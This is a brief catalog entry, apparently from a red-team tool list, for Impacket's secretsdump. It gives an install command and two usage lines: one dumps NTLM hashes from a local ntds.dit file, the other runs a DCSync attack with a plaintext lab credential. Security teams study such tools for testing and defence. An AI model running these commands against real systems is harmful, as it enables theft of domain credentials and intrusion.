---
name: "secretsdump"
url: "https://github.com/fortra/impacket/blob/master/examples/secretsdump.py"
tagline: "Remote hash dumper"
order: 2
added: 2023-01-02
---

A utility that is part of the Impacket library that can be used to extract password hashes and other secrets from a Windows system. 

It does this by interacting with the Security Account Manager (SAM) database on the system and extracting the hashed passwords and other information, such as:

- Password hashes for local accounts
- Kerberos tickets and keys
- LSA Secrets

**Install:** 

```bash
python3 -m pip install impacket
```

**Usage:** 

```bash
# Extract NTLM hashes with local files
secretsdump.py -ntds /root/ntds_cracking/ntds.dit -system /root/ntds_cracking/systemhive LOCAL

# DCSync attack and dump the NTLM hashes of all domain users.
secretsdump.py -dc-ip 10.10.10.30 MEGACORP.LOCAL/svc_bes:Sheffield19@10.10.10.30
```

![image](https://user-images.githubusercontent.com/100603074/210266110-8f60d6e8-009a-4dea-9e33-8a712aeaf2ac.png)

*Image used from https://riccardoancarani.github.io/2020-05-10-hunting-for-impacket/#secretsdumppy*
